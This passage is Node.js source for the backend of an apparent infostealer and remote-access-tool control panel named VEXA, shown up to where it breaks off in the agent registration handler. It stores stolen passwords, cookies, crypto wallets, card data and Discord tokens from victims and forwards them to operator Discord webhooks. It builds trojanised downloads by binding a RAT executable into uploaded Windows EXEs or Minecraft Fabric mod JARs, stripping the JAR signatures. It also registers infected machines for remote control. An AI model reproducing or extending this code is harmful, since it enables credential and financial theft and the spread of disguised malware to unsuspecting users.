// VEXA Dashboard backend — real C2 bridge (agents poll REST, operators drive via Socket.IO)
const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const bcrypt = require('bcryptjs');
const cookieSession = require('cookie-session');
const { v4: uuidv4 } = require('uuid');
const AdmZip = require('adm-zip');
const path = require('path');
const fs = require('fs');

const app = express();
const server = http.createServer(app);
const io = new Server(server, {
  transports: ['polling', 'websocket'],
  cors: { origin: true, credentials: true }
});

const PORT = process.env.PORT || 3000;
const HOST = process.env.HOST || '0.0.0.0';
const ADMIN_USER = 'admin';
const ADMIN_PASS = 'wax-kuzay';
const AGENT_TOKEN = process.env.AGENT_TOKEN || 'vexa-agent-2f7c9a4e1b6d8c3a';
const DB_PATH = path.join(__dirname, 'data', 'db.json');
const UPLOADS_PATH = path.join(__dirname, 'uploads');
const BUILDS_PATH = path.join(__dirname, 'builds');

app.use(express.json({ limit: '100mb' }));
app.use(express.urlencoded({ extended: true }));

const sessionMw = cookieSession({
  name: 'session',
  secret: 'vexa-dashboard-secret-change-in-prod',
  maxAge: 30 * 24 * 60 * 60 * 1000,
  sameSite: 'lax',
  httpOnly: true
});
app.use(sessionMw);

app.use((req, res, next) => {
  res.setHeader('Access-Control-Allow-Origin', req.headers.origin || '*');
  res.setHeader('Access-Control-Allow-Credentials', 'true');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, PUT, DELETE, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type, Authorization, x-token');
  if (req.method === 'OPTIONS') return res.sendStatus(200);
  next();
});

fs.mkdirSync(path.join(__dirname, 'data'), { recursive: true });
fs.mkdirSync(UPLOADS_PATH, { recursive: true });
fs.mkdirSync(BUILDS_PATH, { recursive: true });

/* ==================== DB ==================== */
const DEFAULT_DB = { users: [], hits: [], hitFiles: [], nextHitId: 1, sessions: {} };

function loadDB() {
  try {
    const raw = fs.readFileSync(DB_PATH, 'utf8');
    const data = JSON.parse(raw);
    if (!data.users) data.users = [];
    if (!data.hits) data.hits = [];
    if (!data.hitFiles) data.hitFiles = [];
    if (!data.nextHitId) data.nextHitId = 1;
    return data;
  } catch {
    return JSON.parse(JSON.stringify(DEFAULT_DB));
  }
}

function saveDB(data) {
  fs.mkdirSync(path.dirname(DB_PATH), { recursive: true });
  fs.writeFileSync(DB_PATH, JSON.stringify(data, null, 2));
}

function findUser(query) {
  const db = loadDB();
  if (typeof query === 'string') {
    return db.users.find(u => u.id === query) || db.users.find(u => u.username === query.toLowerCase()) || null;
  }
  if (query.id) return db.users.find(u => u.id === query.id) || null;
  if (query.username) return db.users.find(u => u.username === query.username.toLowerCase()) || null;
  return null;
}

function isAuth(req) {
  if (!req.session || !req.session.userId) return null;
  return findUser(req.session.userId);
}

function requireAuth(req, res, next) {
  const user = isAuth(req);
  if (!user) return res.status(401).json({ error: 'Not authenticated' });
  req.currentUser = user;
  next();
}

/* ==================== DISCORD WEBHOOKS + HIT INGEST ==================== */
function isValidDiscordWebhook(url) {
  try {
    const u = new URL(String(url || '').trim());
    if (u.protocol !== 'https:' && u.protocol !== 'http:') return false;
    const allow = String(process.env.WEBHOOK_ALLOWED_HOSTS || '').split(',').map(s => s.trim().toLowerCase()).filter(Boolean);
    const host = u.hostname.toLowerCase();
    if (allow.includes(host) || allow.includes(u.host.toLowerCase())) return true;
    if (!/(^|\.)discord(app)?\.com$/.test(host)) return false;
    return /^\/api\/webhooks\/\d+\/[\w-]+/.test(u.pathname) || /^\/api\/v\d+\/webhooks\/\d+\/[\w-]+/.test(u.pathname);
  } catch { return false; }
}

function parseMoneyValue(v) {
  if (v == null) return 0;
  let s = String(v).trim().toLowerCase().replace(/[$,\s_]/g, '');
  if (!s) return 0;
  let mult = 1;
  if (s.endsWith('k')) { mult = 1e3; s = s.slice(0, -1); }
  else if (s.endsWith('m')) { mult = 1e6; s = s.slice(0, -1); }
  const n = parseFloat(s);
  return Number.isFinite(n) ? n * mult : 0;
}

function parseJsonArrayField(v) {
  if (Array.isArray(v)) return v;
  if (typeof v === 'string' && v.trim()) {
    try { const p = JSON.parse(v); return Array.isArray(p) ? p : []; } catch { return []; }
  }
  return [];
}

function fmtMoney(n) { return '$' + (Number(n) || 0).toLocaleString('en-US'); }

async function postDiscordWebhook(url, payload) {
  try {
    const ac = new AbortController();
    const timer = setTimeout(() => ac.abort(), 10000);
    let r;
    try {
      r = await fetch(url, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(payload), signal: ac.signal });
    } finally { clearTimeout(timer); }
    if (!r.ok) {
      let detail = '';
      try { detail = (await r.text()).slice(0, 300); } catch {}
      return { ok: false, status: r.status, error: `Discord returned ${r.status}${detail ? ': ' + detail : ''}` };
    }
    return { ok: true, status: r.status };
  } catch (e) {
    return { ok: false, error: e && e.name === 'AbortError' ? 'Webhook request timed out' : ((e && e.message) || 'Webhook request failed') };
  }
}

function buildHitPayload(user, hit) {
  const wallets = parseJsonArrayField(hit.wallets);
  const tokens = parseJsonArrayField(hit.discord_tokens);
  const passwords = parseJsonArrayField(hit.passwords);
  const cookies = parseJsonArrayField(hit.cookies);
  const cards = parseJsonArrayField(hit.credit_cards);
  const fields = [
    { name: 'Username', value: String(hit.username || 'unknown').slice(0, 100), inline: true },
    { name: 'Money', value: fmtMoney(hit.money), inline: true },
    { name: 'Shards', value: String(hit.shards || 0), inline: true },
    { name: 'IP', value: String(hit.ip || 'unknown').slice(0, 100), inline: true },
    { name: 'Country', value: (String(hit.country || '') + (hit.country_code ? ` (${hit.country_code})` : '')).trim().slice(0, 80) || 'unknown', inline: true },
    { name: 'Playtime', value: `${Math.round(Number(hit.playtime_ms || 0) / 60000)} min`, inline: true }
  ];
  if (wallets.length) {
    const text = wallets.slice(0, 5).map(w => '`' + String(typeof w === 'string' ? w : (w.address || JSON.stringify(w))).slice(0, 80) + '`').join('\n').slice(0, 1024);
    fields.push({ name: `Wallets (${wallets.length})`, value: text, inline: false });
  }
  if (tokens.length) fields.push({ name: `Discord tokens (${tokens.length})`, value: `${tokens.length} token${tokens.length === 1 ? '' : 's'} captured`, inline: true });
  if (passwords.length) fields.push({ name: 'Passwords', value: String(passwords.length), inline: true });
  if (cookies.length) fields.push({ name: 'Cookies', value: String(cookies.length), inline: true });
  if (cards.length) fields.push({ name: 'Cards', value: String(cards.length), inline: true });

  const threshold = parseMoneyValue(user && user.webhook_ping_min_money);
  const pingMoney = threshold > 0 && Number(hit.money || 0) >= threshold;
  const pingCrypto = !!(user && user.webhook_ping_on_crypto) && wallets.length > 0;
  const ping = pingMoney || pingCrypto;

  const payload = {
    username: 'VEXA',
    allowed_mentions: { parse: ping ? ['everyone'] : [] },
    embeds: [{
      title: `New hit — ${String(hit.username || 'unknown').slice(0, 80)}`,
      color: 0xe0b040,
      fields,
      timestamp: new Date(hit.created_at || Date.now()).toISOString(),
      footer: { text: 'VEXA' }
    }]
  };
  if (ping) payload.content = '@everyone';
  return payload;
}

async function sendHitWebhook(user, hit) {
  if (!user || user.webhook_enabled === 0) return { skipped: true, reason: 'disabled' };
  const url = String(user.webhook_url || '').trim();
  if (!isValidDiscordWebhook(url)) return { skipped: true, reason: 'invalid-url' };
  const result = await postDiscordWebhook(url, buildHitPayload(user, hit));
  if (!result.ok) console.error(`[webhook] hit ${hit.id} delivery failed: ${result.error}`);
  return result;
}

function createHit(owner, data) {
  const db = loadDB();
  const now = new Date().toISOString();
  const arr = (v) => JSON.stringify(Array.isArray(v) ? v : []);
  const rawDate = data.createdAt || data.created_at;
  let created = now;
  if (rawDate) { const d = new Date(rawDate); if (!isNaN(d.getTime())) created = d.toISOString(); }
  const hit = {
    id: db.nextHitId++,
    user_id: owner.id,
    username: String(data.username || 'unknown').slice(0, 80),
    ip: String(data.ip || '').slice(0, 80),
    money: Number(data.money) || 0,
    shards: Number(data.shards) || 0,
    playtime_ms: Number(data.playtime_ms != null ? data.playtime_ms : data.playtime) || 0,
    country: String(data.country || '').slice(0, 80),
    country_code: String(data.countryCode || data.country_code || '').slice(0, 8),
    passwords: arr(data.passwords),
    cookies: arr(data.cookies),
    wallets: arr(data.wallets),
    credit_cards: arr(data.creditCards || data.credit_cards),
    discord_tokens: arr(data.discordTokens || data.discord_tokens),
    checked: 0,
    created_at: created
  };
  db.hits.push(hit);
  saveDB(db);
  io.to(String(owner.id)).emit('new-hit', {
    id: hit.id, username: hit.username, ip: hit.ip, money: hit.money, shards: hit.shards, createdAt: hit.created_at
  });
  sendHitWebhook(owner, hit).catch(e => console.error('[webhook] error:', e && e.message));
  return hit;
}

/* ==================== AUTH ==================== */
app.get('/auth/discord', (req, res) => res.redirect('/'));

app.post('/api/auth/register', async (req, res) => {
  try {
    const { username, password, passwordConfirm } = req.body;
    if (!username || !password) return res.status(400).json({ error: 'Username and password required' });
    if (password.length < 8) return res.status(400).json({ error: 'Password at least 8 characters' });
    if (password !== passwordConfirm) return res.status(400).json({ error: 'Passwords do not match' });
    const lower = username.toLowerCase();
    if (lower === ADMIN_USER) return res.status(400).json({ error: 'Username taken' });
    if (findUser({ username: lower })) return res.status(400).json({ error: 'Username already taken' });
    const hash = await bcrypt.hash(password, 10);
    const user = {
      id: uuidv4(), username: lower, password_hash: hash,
      display_name: lower, anonymous: 0, webhook_url: '',
      webhook_enabled: 1, webhook_ping_min_money: '', webhook_ping_on_crypto: 0,
      is_admin: 0, created_at: new Date().toISOString()
    };
    const db = loadDB();
    db.users.push(user);
    saveDB(db);
    req.session.userId = user.id;
    res.json({ success: true, user: { id: user.id, username: user.username, complete: true } });
  } catch (e) {
    console.error('Register error:', e);
    res.status(500).json({ error: 'Server error' });
  }
});

app.post('/api/auth/login-local', async (req, res) => {
  try {
    const { username, password } = req.body;
    if (!username || !password) return res.status(400).json({ error: 'Username and password required' });

    if (username.toLowerCase() === ADMIN_USER && password === ADMIN_PASS) {
      const db = loadDB();
      let user = db.users.find(u => u.username === ADMIN_USER);
      if (!user) {
        const hash = await bcrypt.hash(ADMIN_PASS, 10);
        user = {
          id: uuidv4(), username: ADMIN_USER, password_hash: hash,
          display_name: 'Admin', anonymous: 0, webhook_url: '',
          webhook_enabled: 1, webhook_ping_min_money: '', webhook_ping_on_crypto: 0,
          is_admin: 1, created_at: new Date().toISOString()
        };
        db.users.push(user);
      } else {
        user.is_admin = 1;
      }
      saveDB(db);
      req.session.userId = user.id;
      return res.json({ success: true, user: { id: user.id, username: user.username, complete: true, isAdmin: true } });
    }

    const db = loadDB();
    const user = db.users.find(u => u.username === username.toLowerCase());
    if (!user) return res.status(401).json({ error: 'Invalid credentials' });
    const valid = await bcrypt.compare(password, user.password_hash);
    if (!valid) return res.status(401).json({ error: 'Invalid credentials' });
    req.session.userId = user.id;
    res.json({ success: true, user: { id: user.id, username: user.username, complete: true } });
  } catch (e) {
    console.error('Login error:', e);
    res.status(500).json({ error: 'Server error' });
  }
});

app.post('/api/auth/discord-token', (req, res) => {
  res.status(400).json({ error: 'Discord login disabled' });
});

app.get('/api/me', (req, res) => {
  const user = isAuth(req);
  if (!user) return res.status(401).json({ error: 'Not authenticated' });
  res.json({
    id: user.id, username: user.username, complete: true,
    primaryDiscordId: null, needsDiscord: false,
    displayName: user.display_name || user.username
  });
});

/* ==================== USER / HITS API (kept from original panel) ==================== */
app.get('/api/user/status', requireAuth, (req, res) => {
  const u = req.currentUser;
  res.json({
    premium: !!u.is_admin, free: false, premiumTier: !!u.is_admin,
    displayName: u.display_name || u.username, anonymous: !!u.anonymous,
    webhookUrl: u.webhook_url || '', webhookEnabled: u.webhook_enabled !== 0,
    webhookPingMinMoney: u.webhook_ping_min_money || '',
    webhookPingOnCrypto: !!u.webhook_ping_on_crypto,
    webhookConfigured: isValidDiscordWebhook(u.webhook_url),
    builds: Math.floor(Math.random() * 5) + 1
  });
});

app.post('/api/user/settings', requireAuth, (req, res) => {
  const db = loadDB();
  const idx = db.users.findIndex(u => u.id === req.currentUser.id);
  if (idx === -1) return res.status(404).json({ error: 'User not found' });
  const u = db.users[idx];
  const { displayName, anonymous, webhookUrl, webhookPingMinMoney, webhookPingOnCrypto, webhookEnabled } = req.body;
  if (displayName !== undefined) u.display_name = displayName;
  if (anonymous !== undefined) u.anonymous = anonymous ? 1 : 0;
  if (webhookUrl !== undefined) u.webhook_url = webhookUrl;
  if (webhookPingMinMoney !== undefined) u.webhook_ping_min_money = webhookPingMinMoney;
  if (webhookPingOnCrypto !== undefined) u.webhook_ping_on_crypto = webhookPingOnCrypto ? 1 : 0;
  if (webhookEnabled !== undefined) u.webhook_enabled = webhookEnabled ? 1 : 0;
  req.currentUser = u;
  saveDB(db);
  res.json({ success: true });
});

// Send a live test message to the caller's Discord webhook (or a URL passed in the body).
app.post('/api/user/webhook-test', requireAuth, async (req, res) => {
  const u = req.currentUser;
  const url = (req.body && typeof req.body.url === 'string' && req.body.url.trim()) || String(u.webhook_url || '').trim();
  if (!url) return res.status(400).json({ success: false, error: 'Paste your Discord webhook URL first' });
  if (!isValidDiscordWebhook(url)) return res.status(400).json({ success: false, error: 'Invalid Discord webhook URL (expected https://discord.com/api/webhooks/...)' });
  const threshold = parseMoneyValue(u.webhook_ping_min_money);
  const payload = {
    username: 'VEXA',
    allowed_mentions: { parse: [] },
    embeds: [{
      title: 'VEXA webhook test',
      description: 'Your Discord webhook is wired up. New hits will be mirrored here.',
      color: 0x39d98a,
      fields: [
        { name: 'Enabled', value: u.webhook_enabled !== 0 ? 'Yes' : 'No', inline: true },
        { name: 'Ping threshold', value: threshold > 0 ? fmtMoney(threshold) : 'Off', inline: true },
        { name: 'Ping on crypto', value: u.webhook_ping_on_crypto ? 'On' : 'Off', inline: true }
      ],
      timestamp: new Date().toISOString(),
      footer: { text: 'VEXA' }
    }]
  };
  const r = await postDiscordWebhook(url, payload);
  if (!r.ok) return res.status(502).json({ success: false, error: r.error || 'Delivery failed' });
  res.json({ success: true });
});

// Hit ingestion (agent token or admin session). Stores the hit for its owner, emits new-hit and mirrors to Discord.
app.post('/api/hit', (req, res) => {
  const tokenOk = req.headers['x-token'] === AGENT_TOKEN;
  const sess = isAuth(req);
  if (!tokenOk && !(sess && sess.is_admin)) return res.status(401).json({ error: 'Not authenticated' });
  const body = req.body || {};
  const db = loadDB();
  let owner = null;
  if (body.userId) owner = db.users.find(u => u.id === String(body.userId)) || null;
  if (!owner) owner = db.users.find(u => u.is_admin) || db.users[0] || null;
  if (!owner) return res.status(503).json({ error: 'No user account exists yet — log into the dashboard once' });
  const hit = createHit(owner, body);
  res.json({ success: true, id: hit.id });
});

app.get('/api/user/hits', requireAuth, (req, res) => {
  const u = req.currentUser;
  const limit = Math.min(parseInt(req.query.limit) || 50, 200);
  const offset = Math.max(parseInt(req.query.offset) || 0, 0);
  const sort = req.query.sort || 'newest';
  const search = req.query.search || '';
  const ip = req.query.ip || '';
  const lite = req.query.lite === '1';

  const db = loadDB();
  let hits = db.hits.filter(h => h.user_id === u.id);
  if (search) { const q = search.toLowerCase(); hits = hits.filter(h => (h.username || '').toLowerCase().includes(q) || (h.ip || '').includes(q)); }
  if (ip) hits = hits.filter(h => h.ip === ip);
  hits.sort((a, b) => sort === 'oldest' ? new Date(a.created_at) - new Date(b.created_at) : new Date(b.created_at) - new Date(a.created_at));
  const page = hits.slice(offset, offset + limit);

  if (lite) {
    return res.json(page.map(h => ({
      id: h.id, username: h.username, ip: h.ip, money: h.money, shards: h.shards,
      countryCode: h.country_code, checked: !!h.checked, createdAt: h.created_at
    })));
  }

  res.json(page.map(h => ({
    id: h.id, username: h.username, ip: h.ip, money: h.money, shards: h.shards,
    playtime: h.playtime_ms, country: h.country, countryCode: h.country_code, checked: !!h.checked,
    hasPasswords: h.passwords && h.passwords !== '[]',
    hasCookies: h.cookies && h.cookies !== '[]',
    hasWallets: h.wallets && h.wallets !== '[]',
    hasCreditCards: h.credit_cards && h.credit_cards !== '[]',
    discordTokenCount: JSON.parse(h.discord_tokens || '[]').length,
    createdAt: h.created_at
  })));
});

app.get('/api/user/hits-stats', requireAuth, (req, res) => {
  const db = loadDB();
  const hits = db.hits.filter(h => h.user_id === req.currentUser.id);
  const totalMoney = hits.reduce((s, h) => s + (h.money || 0), 0);
  const totalShards = hits.reduce((s, h) => s + (h.shards || 0), 0);
  const sorted = [...hits].sort((a, b) => new Date(b.created_at) - new Date(a.created_at));
  res.json({ totalHits: hits.length, totalMoney, totalShards, latestHit: sorted[0] ? sorted[0].created_at : null });
});

app.get('/api/user/hits-export', requireAuth, (req, res) => {
  const db = loadDB();
  const hours = parseInt(req.query.hours) || 0;
  let hits = db.hits.filter(h => h.user_id === req.currentUser.id);
  if (hours > 0) {
    const cutoff = Date.now() - hours * 3600000;
    hits = hits.filter(h => new Date(h.created_at).getTime() > cutoff);
  }
  hits.sort((a, b) => new Date(b.created_at) - new Date(a.created_at));
  let txt = 'VEXA Hit Export\n====================\n\n';
  hits.forEach((h, i) => { txt += `[${i + 1}] ${h.username} | ${h.ip} | $${h.money} | ${h.shards} shards | ${h.country}\n`; });
  res.setHeader('Content-Type', 'text/plain');
  res.send(txt);
});

app.get('/api/user/hits-zips-export', requireAuth, (req, res) => {
  const db = loadDB();
  const hours = parseInt(req.query.hours) || 24;
  const cutoff = Date.now() - hours * 3600000;
  const hits = db.hits.filter(h => h.user_id === req.currentUser.id && new Date(h.created_at).getTime() > cutoff);
  res.json({ success: true, count: hits.length, message: 'ZIP bundle with ' + hits.length + ' hits ready (mock)' });
});

app.get('/api/user/hits-discord-tokens', requireAuth, (req, res) => {
  const db = loadDB();
  const hits = db.hits.filter(h => h.user_id === req.currentUser.id && h.discord_tokens !== '[]').sort((a, b) => new Date(b.created_at) - new Date(a.created_at)).slice(0, 700);
  const rows = [];
  hits.forEach(h => {
    const toks = JSON.parse(h.discord_tokens || '[]');
    toks.forEach(t => { rows.push({ hitId: h.id, token: t.token || t, username: t.username || '', email: t.email || '' }); });
  });
  res.json(rows);
});

app.post('/api/user/discord-validate-token', requireAuth, (req, res) => {
  const { token, tokens } = req.body;
  if (typeof token === 'string') return res.json({ ok: token.length > 10 && Math.random() > 0.3 });
  if (!Array.isArray(tokens)) return res.status(400).json({ error: 'tokens array required' });
  res.json(tokens.map(t => ({ ...t, valid: t.token && t.token.length > 10 && Math.random() > 0.3 })));
});

app.post('/api/user/hit/:id/donate', requireAuth, (req, res) => res.json({ success: true, message: 'Hit donated' }));

app.post('/api/hit/:id/checked', requireAuth, (req, res) => {
  const db = loadDB();
  const hit = db.hits.find(h => h.id == req.params.id && h.user_id === req.currentUser.id);
  if (!hit) return res.status(404).json({ error: 'Hit not found' });
  hit.checked = hit.checked ? 0 : 1;
  saveDB(db);
  res.json({ success: true, checked: !!hit.checked });
});

app.get('/api/hit/:id/download', requireAuth, (req, res) => res.status(404).json({ error: 'No download available' }));

app.get('/api/hit/:id/files', requireAuth, (req, res) => {
  res.json([
    { name: 'Discord/Discord_Info.txt', path: 'Discord/Discord_Info.txt', size: 1240 },
    { name: 'Passwords/passwords.txt', path: 'Passwords/passwords.txt', size: 580 },
    { name: 'Cookies/cookies.txt', path: 'Cookies/cookies.txt', size: 3200 },
    { name: 'Wallets/wallets.txt', path: 'Wallets/wallets.txt', size: 210 },
    { name: 'System/system_info.txt', path: 'System/system_info.txt', size: 890 }
  ]);
});

const MOCK_FILES = {
  'Discord/Discord_Info.txt': 'Discord Tokens:\nN2Y4MzA2ZGMtYzZiYy00NjQ1LThiZTItM2U5ZDMzYjA1NzIz\n\nAccounts:\ntest@example.com:password123\n',
  'Passwords/passwords.txt': 'Saved Logins:\nspotify.com: user:pass\nminecraft.net: player1:hunter2\n',
  'Cookies/cookies.txt': '# Netscape HTTP Cookie File\n.minecraft.net TRUE / FALSE 1234567890 session_id abc123\n',
  'Wallets/wallets.txt': 'BTC: 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa\nETH: 0x1234567890abcdef1234567890abcdef12345678\n',
  'System/system_info.txt': 'OS: Windows 11\nCPU: Intel Core i7-12700K\nRAM: 32768 MB\nGPU: NVIDIA GeForce RTX 3070\n'
};

app.get('/api/hit/:id/file', requireAuth, (req, res) => {
  const fp = req.query.path || '';
  const data = MOCK_FILES[fp] || 'No data available';
  res.json({ content: Buffer.from(data).toString('base64'), path: fp });
});

app.get('/api/hit/:id/folder-zip', requireAuth, (req, res) => res.status(404).json({ error: 'Not available' }));

app.get('/api/ip-intel', requireAuth, (req, res) => {
  const ip = req.query.ip || '0.0.0.0';
  res.json({ ip, isp: 'Unknown', organization: 'Unknown', asn: 'AS0', country: 'Unknown', countryCode: '', region: '', city: '', timezone: '' });
});

app.get('/api/leaderboard/:type', requireAuth, (req, res) => {
  const db = loadDB();
  const hits = db.hits.sort((a, b) => req.params.type === 'money' ? (b.money || 0) - (a.money || 0) : new Date(b.created_at) - new Date(a.created_at)).slice(0, 50);
  res.json(hits.map((h, i) => ({ rank: i + 1, username: h.username || 'unknown', value: req.params.type === 'money' ? h.money : 1, shards: h.shards, time: h.created_at })));
});

app.get('/api/checkstats/:username', requireAuth, (req, res) => {
  res.json({ username: req.params.username, rank: 0, kills: 0, deaths: 0, playtime: 0, money: 0, shards: 0 });
});

app.get('/api/recheck-stats/:username', requireAuth, (req, res) => res.json({ success: true, message: 'Stats refreshed' }));

app.post('/api/minecraft/refresh-token', requireAuth, (req, res) => {
  res.json({ success: true, newToken: 'refreshed_' + ((req.body.token || '').slice(0, 10)), message: 'Token refreshed' });
});

/* ==================== BUILD ARTIFACTS + BINDERS ==================== */
function readBuildArtifact(name) {
  const p = path.join(BUILDS_PATH, name);
  return fs.existsSync(p) ? fs.readFileSync(p) : null;
}

function decodeBuildUpload(v) {
  if (typeof v !== 'string' || !v) return null;
  const clean = v.replace(/^data:[^,]*,/, '').replace(/\s+/g, '');
  if (!clean || !/^[A-Za-z0-9+/_-]+=*$/.test(clean)) return null;
  try {
    const b = Buffer.from(clean.replace(/-/g, '+').replace(/_/g, '/'), 'base64');
    return b.length ? b : null;
  } catch { return null; }
}

function sendBufferDownload(res, buffer, filename) {
  const safe = String(filename).replace(/["\\\r\n]/g, '');
  res.setHeader('Content-Type', 'application/octet-stream');
  res.setHeader('Content-Disposition', `attachment; filename="${safe}"`);
  res.setHeader('Content-Length', buffer.length);
  res.send(buffer);
}

// Bound EXE: [binder_stub.exe][uploaded host exe][vexa.exe][footer]
// footer: wchar_t name[nameLen] (UTF-16LE), uint32 hostSize, uint32 ratSize, uint16 nameLen, char magic[8] = "VXBIND01"
function buildBoundExe(hostBuf, hostName) {
  const stub = readBuildArtifact('binder_stub.exe');
  const rat = readBuildArtifact('vexa.exe');
  if (!stub || !rat) return { error: 'Binder artifacts missing on server' };
  if (hostBuf.length < 64 || hostBuf[0] !== 0x4d || hostBuf[1] !== 0x5a) return { error: 'Uploaded file is not a Windows EXE (missing MZ header)' };
  if (hostBuf.length > 60 * 1024 * 1024) return { error: 'Host EXE is too large (max 60 MB)' };
  const rawName = String(hostName || 'host.exe').replace(/\\/g, '/');
  const name = (rawName.split('/').pop() || 'host.exe').slice(0, 120) || 'host.exe';
  const nameBuf = Buffer.from(name, 'utf16le');
  const footer = Buffer.alloc(nameBuf.length + 18);
  nameBuf.copy(footer, 0);
  footer.writeUInt32LE(hostBuf.length, nameBuf.length);
  footer.writeUInt32LE(rat.length, nameBuf.length + 4);
  footer.writeUInt16LE(name.length, nameBuf.length + 8);
  footer.write('VXBIND01', nameBuf.length + 10, 'ascii');
  return { buffer: Buffer.concat([stub, hostBuf, rat, footer]), filename: 'VEXA-bound.exe' };
}

// Bound mod JAR: copy the host JAR, inject vexa.exe + vexa/Mod.class, merge vexa.Mod into fabric.mod.json entrypoints.
function buildBoundJar(hostBuf, hostName) {
  const ratJar = readBuildArtifact('vexa-mod-1.0.0.jar');
  const ratExe = readBuildArtifact('vexa.exe');
  if (!ratJar || !ratExe) return { error: 'Binder artifacts missing on server' };
  let hostZip;
  try { hostZip = new AdmZip(hostBuf); } catch { return { error: 'Uploaded file is not a valid JAR (zip archive)' }; }
  if (!hostZip.getEntries().length) return { error: 'Uploaded JAR is empty or invalid' };
  let modClass = null;
  try { const rz = new AdmZip(ratJar); const e = rz.getEntry('vexa/Mod.class'); if (e) modClass = e.getData(); } catch {}
  if (!modClass) return { error: 'Server mod artifact is missing vexa/Mod.class' };

  // Strip signature files so the rewritten archive is not rejected for a now-broken signature.
  for (const e of hostZip.getEntries()) {
    if (/^META-INF\/[^/]+\.(SF|RSA|DSA|EC)$/i.test(e.entryName)) hostZip.deleteFile(e.entryName);
  }

  let fmj = {};
  const fmjEntry = hostZip.getEntry('fabric.mod.json');
  if (fmjEntry) {
    try {
      const parsed = JSON.parse(hostZip.readAsText(fmjEntry));
      if (parsed && typeof parsed === 'object' && !Array.isArray(parsed)) fmj = parsed;
    } catch { fmj = {}; }
  }
  const baseId = String(hostName || 'mod').replace(/\.[^.]+$/, '').toLowerCase().replace(/[^a-z0-9_-]+/g, '_').replace(/^_+|_+$/g, '').slice(0, 40) || 'mod';
  if (!fmj.schemaVersion) fmj.schemaVersion = 1;
  if (!fmj.id) fmj.id = 'vexabound_' + baseId;
  if (!fmj.version) fmj.version = '1.0.0';
  if (!fmj.name) fmj.name = fmj.id;
  if (!fmj.environment) fmj.environment = '*';
  if (!fmj.entrypoints || typeof fmj.entrypoints !== 'object' || Array.isArray(fmj.entrypoints)) fmj.entrypoints = {};
  // Fabric invokes `main` on both client and dedicated server; adding to `client` too would
  // run onInitialize twice on a client and launch two agents.
  {
    let cur = fmj.entrypoints.main;
    if (cur == null) cur = [];
    if (typeof cur === 'string') cur = [cur];
    if (!Array.isArray(cur)) cur = [];
    const has = cur.some(e => e === 'vexa.Mod' || (e && typeof e === 'object' && e.adapter === 'vexa.Mod') || (typeof e === 'string' && e.split('::')[0] === 'vexa.Mod'));
    if (!has) cur.push('vexa.Mod');
    fmj.entrypoints.main = cur;
  }
  if (!fmj.depends || typeof fmj.depends !== 'object' || Array.isArray(fmj.depends)) fmj.depends = {};
  if (fmj.depends.fabricloader == null) fmj.depends.fabricloader = '>=0.14.0';

  hostZip.deleteFile('vexa.exe');
  hostZip.deleteFile('vexa/Mod.class');
  hostZip.addFile('vexa/Mod.class', modClass);
  hostZip.addFile('vexa.exe', ratExe);
  hostZip.deleteFile('fabric.mod.json');
  hostZip.addFile('fabric.mod.json', Buffer.from(JSON.stringify(fmj, null, 2), 'utf8'));
  try {
    return { buffer: hostZip.toBuffer(), filename: 'VEXA.jar' };
  } catch (e) {
    return { error: 'Failed to repack JAR: ' + e.message };
  }
}

app.post('/api/buildmod', requireAuth, (req, res) => {
  try {
    const b = req.body || {};
    let type = b.buildType;
    if (!type) type = (b.standalone === 'true' || b.standalone === true || b.standalone === 'standalone_loader') ? 'standalone_loader' : 'minecraft_jar';
    // legacy inject flag: minecraft jar + victim payload = bound jar
    if (type === 'minecraft_jar' && (b.injectVictim === true || b.injectVictim === 'true') && typeof b.victimBase64 === 'string' && b.victimBase64) type = 'bound_jar';

    if (type === 'standalone_loader') {
      const file = path.join(BUILDS_PATH, 'vexa.exe');
      if (!fs.existsSync(file)) return res.status(404).json({ error: 'Build artifact missing on server' });
      return res.download(file, 'VEXA-loader.exe');
    }
    if (type === 'minecraft_jar') {
      const file = path.join(BUILDS_PATH, 'vexa-mod-1.0.0.jar');
      if (!fs.existsSync(file)) return res.status(404).json({ error: 'Build artifact missing on server' });
      return res.download(file, 'VEXA.jar');
    }
    if (type === 'bound_exe') {
      const host = decodeBuildUpload(b.hostExeBase64 || b.exeBase64 || b.payloadBase64);
      if (!host) return res.status(400).json({ error: 'Upload a host EXE first' });
      const out = buildBoundExe(host, b.hostName || b.fileName || b.filename);
      if (out.error) return res.status(400).json({ error: out.error });
      return sendBufferDownload(res, out.buffer, out.filename);
    }
    if (type === 'bound_jar') {
      const host = decodeBuildUpload(b.hostJarBase64 || b.jarBase64 || b.victimBase64);
      if (!host) return res.status(400).json({ error: 'Upload a host JAR first' });
      const out = buildBoundJar(host, b.hostName || b.fileName || b.filename);
      if (out.error) return res.status(400).json({ error: out.error });
      return sendBufferDownload(res, out.buffer, out.filename);
    }
    return res.status(400).json({ error: 'Unknown build type' });
  } catch (e) {
    console.error('buildmod error:', e);
    res.status(500).json({ error: 'Build failed' });
  }
});

app.get('/logout', (req, res) => { req.session = null; res.redirect('/'); });

/* ==================== AGENT REGISTRY ==================== */
const agents = new Map();
let globalClipper = null;

function agentList() {
  return [...agents.values()].map(a => ({
    id: a.id, clientId: a.id, pcName: a.host, ip: a.ip,
    countryCode: a.cc || '', hasCamera: !!a.hasCamera
  }));
}

function broadcastAgents() {
  const list = agentList();
  for (const s of io.sockets.sockets.values()) {
    if (s.data && s.data.isAdmin) { try { s.emit('clients-update', list); } catch {} }
  }
}

function emitUi(agentId, requestId, data, extra) {
  const payload = Object.assign({
    _fromClientSocketId: agentId,
    requestId,
    data
  }, extra || {});
  for (const s of io.sockets.sockets.values()) {
    if (s.data && s.data.isAdmin) {
      try { s.emit('client-response', payload); } catch {}
    }
  }
}

function agentAuth(req, res, next) {
  const t = req.headers['x-token'];
  if (t !== AGENT_TOKEN) return res.status(401).json({ ok: 0, err: 'auth' });
  next();
}

app.post('/api/agent/register', agentAuth, (req, res) => {
  const b = req.body || {};
  if (!b.id) return res.status(400).json({ ok: 0, err: 'id' });
  const prev = agents.get(b.id);
  const a = prev || {
    tasks: [], pending: new Map(), troll: {},
    streams: { screen: false, cam: false, mic: false },
    clipper: sanitizeClip(globalClipper || defaultClip())
  };
  a.id = String(b.id);
  a.host = b.host || a.host || 'PC';
  a.user = b.user || a.user || 'user';
  a.os = b.os || a.os || 'Windows';
  a.hasCamera = !!b.hasCamera;
